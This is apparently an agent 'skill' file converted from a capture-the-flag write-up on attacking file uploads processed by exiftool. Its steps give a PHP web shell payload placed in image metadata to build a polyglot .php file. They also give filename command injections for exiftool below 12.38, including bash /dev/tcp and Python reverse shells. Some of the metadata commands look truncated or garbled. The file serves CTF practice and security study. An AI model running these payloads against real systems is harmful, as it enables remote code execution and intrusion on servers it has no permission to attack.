---
id: challenge-file-upload-attack-on-exiftool-0bd2dd
name: file upload attack on exiftool
description: We might be able to execute remote code by polyglotting the original plain image file. At first, create a blank image file as below, but this step may be not required if you already have some image file. Then insert OS command with exiftool.
category: pwn
triggers: [file upload attack on exiftool, general, unknown, file, upload, attack, exiftool]
tools: [python, file, exiftool]
artifacts: [.jpg, .png]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-f23753ee537b
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# file upload attack on exiftool

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-f23753ee537b.json` (`TECH-3AA8CB5B07C3819F`)
**Source validation:** `imported`

## When to use

- file upload attack on exiftool
- general
- Unknown

## Steps

### 1. Polyglot Attack

We might be able to execute remote code by polyglotting the original plain image file. At first, create a blank image file as below, but this step may be not required if you already have some image file. Then insert OS command with exiftool.

```bash
convert -size 32x32 xc:white test.jpg
```

### 2. Polyglot Attack (command 2)

We might be able to execute remote code by polyglotting the original plain image file. At first, create a blank image file as below, but this step may be not required if you already have some image file. Then insert OS command with exiftool.

```bash
exiftool -Comment="" example.png
exiftool -Comment='"; system($_GET['cmd']); ?>' exploit.png
exiftool -Comment="" example.jpg -o polyglot.php
```

### 3. Command Injection (version < v12.38)

On Exiftool version lower than 12.38, we can inject OS command in the filename when uploading.

```bash
# Ping
filename="touch test; ping -c 1 {target_ip} |"

# Reverse shell
filename="touch test; bash -i >& /dev/tcp/{target_ip}/4444 0>&1 |"
filename="touch test; bash -c \"bash -i >& /dev/tcp/{target_ip}/4444 0>&1\" |"
filename="touch test; python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"{target_ip}\", 1234));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"bash\")' |"
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
